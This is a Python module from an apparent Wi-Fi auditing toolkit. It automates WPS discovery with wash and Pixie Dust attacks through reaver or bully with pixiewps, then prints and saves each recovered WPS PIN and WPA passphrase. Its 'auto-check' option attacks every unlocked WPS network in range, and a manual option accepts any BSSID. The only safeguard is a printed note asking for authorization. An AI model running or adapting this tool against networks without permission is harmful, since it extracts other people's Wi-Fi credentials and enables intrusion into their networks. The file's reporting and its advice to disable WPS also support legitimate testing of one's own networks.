"""Модуль автоматического аудита WPS и проверки уязвимости Pixie Dust."""

from __future__ import annotations

import json
import re
import shutil
import subprocess
from dataclasses import asdict, dataclass
from datetime import datetime
from typing import Any

from v1wifi.core import (
    build_bash_command,
    ensure_dir,
    ensure_monitor_interface,
    is_valid_channel,
    is_valid_mac,
    load_config,
    parse_int_in_range,
    prompt_with_default,
    run_interruptible_scan,
    scan_wifi_networks,
    send_desktop_notification,
)
from v1wifi.i18n import pick
from v1wifi.oui import lookup_vendor
from v1wifi.ui import CYAN, GRAY, GREEN, MAGENTA, YELLOW, print_box, print_gradient_banner, style

BANNER = r'''
██╗░░░██╗░░███╗░░░██╗░░░░░░░██╗██╗███████╗██╗░░░░░░██╗░░░░░░░██╗██████╗░░██████╗
██║░░░██║░████║░░░██║░░██╗░░██║██║██╔════╝██║░░░░░░██║░░██╗░░██║██╔══██╗██╔════╝
╚██╗░██╔╝██╔██║░░░╚██╗████╗██╔╝██║█████╗░░██║█████╗╚██╗████╗██╔╝██████╔╝╚█████╗░
░╚████╔╝░╚═╝██║░░░░████╔═████║░██║██╔══╝░░██║╚════╝░████╔═████║░██╔═══╝░░╚═══██╗
░░╚██╔╝░░███████╗░░╚██╔╝░╚██╔╝░██║██║░░░░░██║░░░░░░░██╔╝░╚██╔╝░██║░░░░░░██████╔╝
░░░╚═╝░░░╚══════╝░░░╚═╝░░░╚═╝░░╚═╝╚═╝░░░░░╚═╝░░░░░░░╚═╝░░░╚═╝░░╚═╝░░░░░░╚═════╝░
'''

PIN_RE = re.compile(r"(?:WPS\s+pin|Pin)\s*[:=]\s*['\"]?(\d{4,8})['\"]?", re.IGNORECASE)
PSK_RE = re.compile(r"(?:WPA\s+PSK|Key)\s*[:=]\s*['\"]?([^\r\n'\"]+)['\"]?", re.IGNORECASE)


@dataclass
class WpsTarget:
    """Обнаруженная точка доступа с активным WPS."""

    bssid: str
    channel: str
    rssi: int
    wps_version: str
    locked: bool
    essid: str


@dataclass
class PixieAuditResult:
    """Результат проверки одной точки доступа на уязвимость Pixie Dust."""

    bssid: str
    essid: str
    channel: str
    status: str
    wps_pin: str = ""
    wpa_psk: str = ""
    details: str = ""


def parse_wash_output(raw_output: str) -> list[WpsTarget]:
    """Разбирает вывод `wash -j` (JSON-строки) или табличный вывод `wash`."""
    by_bssid: dict[str, WpsTarget] = {}

    for raw_line in raw_output.splitlines():
        line = raw_line.strip()
        if not line:
            continue

        if line.startswith("{"):
            try:
                item: dict[str, Any] = json.loads(line)
                bssid = str(item.get("bssid", "")).upper().strip()
                if not is_valid_mac(bssid):
                    continue
                channel = str(item.get("channel", "")).strip()
                rssi = int(item.get("rssi", -100))
                wps_ver = str(item.get("wps_version", "?"))
                locked = bool(item.get("wps_locked", False))
                hidden_lbl = pick("<скрытая сеть>", "<hidden>")
                essid = str(item.get("essid", hidden_lbl)) or hidden_lbl
                by_bssid[bssid] = WpsTarget(
                    bssid=bssid,
                    channel=channel,
                    rssi=rssi,
                    wps_version=wps_ver,
                    locked=locked,
                    essid=essid,
                )
                continue
            except (json.JSONDecodeError, TypeError, ValueError):
                pass

        parts = line.split(maxsplit=6)
        if len(parts) >= 6 and is_valid_mac(parts[0]):
            bssid = parts[0].upper()
            channel = parts[1]
            try:
                rssi = int(parts[2])
            except ValueError:
                rssi = -100
            wps_ver = parts[3]
            locked = parts[4].lower() in {"yes", "true", "1", "locked"}
            essid = parts[6] if len(parts) > 6 else parts[5]
            by_bssid[bssid] = WpsTarget(
                bssid=bssid,
                channel=channel,
                rssi=rssi,
                wps_version=wps_ver,
                locked=locked,
                essid=essid,
            )

    return sorted(by_bssid.values(), key=lambda target: target.rssi, reverse=True)


def analyze_pixie_output(output: str) -> tuple[str, str, str, str]:
    """Анализирует вывод reaver/bully и возвращает (status, pin, psk, details)."""
    lowered = output.lower()

    if "pixiewps" in lowered and ("not found" in lowered or "failed to execute" in lowered):
        return (
            "MISSING_PIXIEWPS",
            "",
            "",
            pick(
                "Не установлена утилита pixiewps (необходима для расчёта WPS PIN).",
                "pixiewps utility is not installed (required to compute WPS PIN).",
            ),
        )

    pin_match = PIN_RE.search(output)
    psk_match = PSK_RE.search(output)
    if pin_match:
        pin = pin_match.group(1)
        psk = psk_match.group(1).strip() if psk_match else ""
        return (
            "VULNERABLE",
            pin,
            psk,
            pick(
                "Точка доступа уязвима к Pixie Dust. Рекомендуется отключить WPS в настройках роутера.",
                "Access point is vulnerable to Pixie Dust. Disable WPS in router settings.",
            ),
        )

    if "ap locked" in lowered or "wps lock" in lowered:
        return ("LOCKED", "", "", pick("WPS заблокирован точкой доступа (rate-limiting / lock).", "WPS locked by access point (rate-limiting / lock)."))

    if "not vulnerable" in lowered or "wps pin not found" in lowered or "pixiewps failed" in lowered:
        return ("NOT_VULNERABLE", "", "", pick("Уязвимость Pixie Dust не подтвердилась.", "Pixie Dust vulnerability not confirmed."))

    if "timeout" in lowered or "failed to associate" in lowered:
        return ("TIMEOUT", "", "", pick("Таймаут обмена кадрами WPS или слабый сигнал.", "WPS frame exchange timeout or weak signal."))

    return ("INCONCLUSIVE", "", "", pick("Не удалось однозначно определить статус (проверьте сигнал/параметры).", "Inconclusive result (check signal/parameters)."))


def scan_wps_targets(iface: str, duration: int, band: str = "") -> list[WpsTarget]:
    """Запускает поиск WPS-точек доступа через `bash.sh wps_scan` с досрочным выходом по Enter."""
    cmd = build_bash_command("wps_scan", iface, str(duration), band)
    _, stdout_data, _ = run_interruptible_scan(
        cmd,
        duration_sec=duration,
        label=pick(f"Поиск WPS-сетей (wash) на {iface}", f"Scanning WPS networks (wash) on {iface}"),
        capture_stdout=True,
    )
    return parse_wash_output(stdout_data)


def run_pixie_check(iface: str, target: WpsTarget, timeout_sec: int, tool: str) -> PixieAuditResult:
    """Выполняет ограниченную по времени проверку Pixie Dust для одной цели."""
    if target.locked:
        return PixieAuditResult(
            bssid=target.bssid,
            essid=target.essid,
            channel=target.channel,
            status="LOCKED",
            details=pick("WPS помечен как заблокированный на уровне маяков (пропущено).", "WPS flagged as locked in beacons (skipped)."),
        )

    print(pick(
        f"\n[*] Проверка {target.essid} ({target.bssid}, CH {target.channel})...",
        f"\n[*] Checking {target.essid} ({target.bssid}, CH {target.channel})...",
    ))
    cmd = build_bash_command("pixie_check", iface, target.bssid, target.channel, str(timeout_sec), tool)

    _, out_text, err_text = run_interruptible_scan(
        cmd,
        duration_sec=timeout_sec,
        label=f"Pixie Dust ({target.bssid})",
        capture_stdout=True,
    )

    combined = f"{out_text}\n{err_text}"
    status, pin, psk, details = analyze_pixie_output(combined)
    print(f"    -> {pick('Статус', 'Status')}: {status} | {details}")
    if status == "VULNERABLE":
        send_desktop_notification(
            "V1Wifi WPS Alert",
            pick(
                f"Найдена уязвимость Pixie Dust: {target.essid} ({target.bssid})",
                f"Pixie Dust vulnerability found: {target.essid} ({target.bssid})",
            ),
            urgency="critical",
        )
    if pin:
        print(f"    -> {pick('Восстановленный WPS PIN', 'Recovered WPS PIN')}: {pin}")
    if psk:
        print(f"    -> WPA PSK: {psk}")

    return PixieAuditResult(
        bssid=target.bssid,
        essid=target.essid,
        channel=target.channel,
        status=status,
        wps_pin=pin,
        wpa_psk=psk,
        details=details,
    )


def _print_targets_table(targets: list[WpsTarget]) -> None:
    """Выводит нумерованную таблицу обнаруженных WPS-сетей с вендором."""
    print(pick("\nНайденные сети с WPS:", "\nDiscovered WPS-enabled networks:"))
    print(f"{'#':<3} {'BSSID':<18} {'CH':<4} {'PWR':<5} {'WPS':<5} {'Locked':<8} {pick('Вендор', 'Vendor'):<16} {'ESSID'}")
    print("-" * 86)
    for idx, t in enumerate(targets, start=1):
        locked_str = pick("Да", "Yes") if t.locked else pick("Нет", "No")
        vendor = lookup_vendor(t.bssid, max_len=15)
        print(f"{idx:<3} {t.bssid:<18} {t.channel:<4} {t.rssi:<5} {t.wps_version:<5} {locked_str:<8} {vendor:<16} {t.essid}")


def _save_report(results: list[PixieAuditResult], reports_dir_name: str) -> None:
    """Сохраняет JSON-отчёт аудита Pixie Dust."""
    if not results:
        return
    reports_dir = ensure_dir(reports_dir_name)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    report_path = reports_dir / f"pixie_audit_{stamp}.json"
    payload = {
        "generated_at": datetime.now().isoformat(timespec="seconds"),
        "total_checked": len(results),
        "vulnerable_count": sum(1 for r in results if r.status == "VULNERABLE"),
        "results": [asdict(r) for r in results],
    }
    report_path.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")
    print(pick(f"\n[+] Отчёт сохранён: {report_path}", f"\n[+] Report saved: {report_path}"))


def _check_wps_tooling() -> bool:
    """Проверяет наличие wash, reaver/bully и pixiewps."""
    missing: list[str] = []
    if not shutil.which("wash"):
        missing.append(pick("wash (пакет reaver)", "wash (reaver package)"))
    if not shutil.which("reaver") and not shutil.which("bully"):
        missing.append(pick("reaver или bully", "reaver or bully"))

    if missing:
        print(pick(
            f"[!] Отсутствуют необходимые утилиты: {', '.join(missing)}.",
            f"[!] Missing required utilities: {', '.join(missing)}.",
        ))
        return False

    if not shutil.which("pixiewps"):
        print(pick("[!] Внимание: утилита 'pixiewps' не найдена в системе.", "[!] Warning: 'pixiewps' utility not found."))
        print(pick("    Без неё расчёт уязвимости Pixie Dust не выполнится.", "    Pixie Dust calculation will not run without it."))
        print(pick("    Установка: sudo pacman -S pixiewps  |  sudo apt install pixiewps\n", "    Install:   sudo pacman -S pixiewps  |  sudo apt install pixiewps\n"))
    return True


def main() -> None:
    """Автоматически включает monitor, сканирует WPS-сети и проверяет Pixie Dust по номеру или авто."""
    print_gradient_banner(BANNER, pick(
        "Автопроверка WPS и уязвимости Pixie Dust",
        "Automated WPS & Pixie Dust Vulnerability Check",
    ))
    print(style(pick(
        "[!] Проводите проверку WPS / Pixie Dust только на собственных или разрешённых сетях.\n",
        "[!] Run WPS / Pixie Dust checks only on your own authorized networks.\n",
    ), YELLOW))

    if not _check_wps_tooling():
        return

    config = load_config()
    iface = ensure_monitor_interface(config)
    if not iface:
        return

    timeout_sec = int(config.get("pixie_timeout_seconds", 45))
    scan_sec = int(config.get("wps_scan_seconds", 15))
    tool = str(config.get("pixie_tool", "auto"))
    reports_dir_name = str(config.get("reports_dir", "reports"))

    band = prompt_with_default(pick(
        "Диапазон WPS-сканирования (пусто=все, 2=2.4ГГц, 5=5ГГц)",
        "WPS scan band (empty=all, 2=2.4GHz, 5=5GHz)",
    ), "")
    targets = scan_wps_targets(iface, scan_sec, band)
    if not targets:
        print(style(pick(
            "[!] Сети с включённым WPS не обнаружены. Проверяем общий эфир для отчёта...",
            "[!] No WPS-enabled networks found. Checking general spectrum for report...",
        ), YELLOW))
        scan_band = "bg" if band in {"", "2", "2g"} else ("a" if band in {"5", "5g"} else "abg")
        regular_nets = scan_wifi_networks(iface, duration_sec=min(scan_sec, 8), band=scan_band)
        if not regular_nets:
            print(pick("[!] В эфире сети не обнаружены.", "[!] No networks found."))
            return
        print(pick("\nСтатус WPS по обнаруженным сетям:", "\nWPS status of detected networks:"))
        print(f"{'#':<3} {'BSSID':<18} {'CH':<4} {'PWR':<5} {pick('Вендор', 'Vendor'):<16} {pick('Статус WPS / Pixie Dust', 'WPS / Pixie Dust Status'):<32} {'ESSID'}")
        print("-" * 100)
        for idx, net in enumerate(regular_nets, start=1):
            vendor = lookup_vendor(net.bssid, max_len=15)
            status_txt = style(pick("WPS выключен (НЕ уязвима)", "WPS disabled (NOT vulnerable)"), GREEN)
            print(f"{idx:<3} {net.bssid:<18} {net.channel:<4} {net.power:<5} {vendor:<16} {status_txt:<41} {net.essid}")
        return

    _print_targets_table(targets)
    rows = [
        f"{style(f'[1-{len(targets)}]', MAGENTA)}  {pick('Проверить конкретную сеть по номеру', 'Check specific network by number')}",
        f"{style('[a]', MAGENTA)}    {pick('Автопроверка всех незаблокированных WPS-сетей', 'Auto-check all unlocked WPS networks')}",
        f"{style('[m]', MAGENTA)}    {pick('Ввести BSSID и канал вручную', 'Enter BSSID and channel manually')}",
        "---",
        f"{style('[0]', GRAY)}    {pick('Назад', 'Back')}",
    ]
    print()
    print_box(pick("ДЕЙСТВИЯ WPS / PIXIE DUST", "WPS / PIXIE DUST ACTIONS"), rows, width=70, border_color=CYAN)

    choice = input(style(pick("\n❯ Выберите действие [a]: ", "\n❯ Select action [a]: "), CYAN)).strip().lower() or "a"
    if choice == "0":
        return

    results: list[PixieAuditResult] = []
    if choice == "a":
        unlocked = [t for t in targets if not t.locked]
        if not unlocked:
            print(pick("[!] Все обнаруженные WPS-сети заблокированы (Locked).", "[!] All discovered WPS networks are locked."))
            return
        print(pick(
            f"[*] Запуск автопроверки для {len(unlocked)} незаблокированных сетей...",
            f"[*] Running auto-check for {len(unlocked)} unlocked networks...",
        ))
        for target in unlocked:
            results.append(run_pixie_check(iface, target, timeout_sec, tool))
    elif choice == "m":
        bssid = prompt_with_default(pick("Введите BSSID точки доступа", "Enter AP BSSID"), str(config.get("default_target_bssid", ""))).upper()
        if not is_valid_mac(bssid):
            print(pick("[!] Неверный формат BSSID.", "[!] Invalid BSSID format."))
            return
        channel = prompt_with_default(pick("Введите канал сети", "Enter network channel"), str(config.get("default_channel", "")))
        if not is_valid_channel(channel):
            print(pick("[!] Некорректный номер канала.", "[!] Invalid channel number."))
            return
        manual = WpsTarget(bssid=bssid, channel=channel, rssi=0, wps_version="?", locked=False, essid="manual-target")
        results.append(run_pixie_check(iface, manual, timeout_sec, tool))
    else:
        idx = parse_int_in_range(choice, 1, len(targets))
        if idx is None:
            print(pick("[!] Неверный выбор.", "[!] Invalid choice."))
            return
        results.append(run_pixie_check(iface, targets[idx - 1], timeout_sec, tool))

    if results:
        print(pick("\n=== Итоги проверки Pixie Dust ===", "\n=== Pixie Dust Check Summary ==="))
        for res in results:
            print(f" - {res.bssid} ({res.essid}, CH {res.channel}): {res.status} — {res.details}")
        _save_report(results, reports_dir_name)


if __name__ == "__main__":
    main()
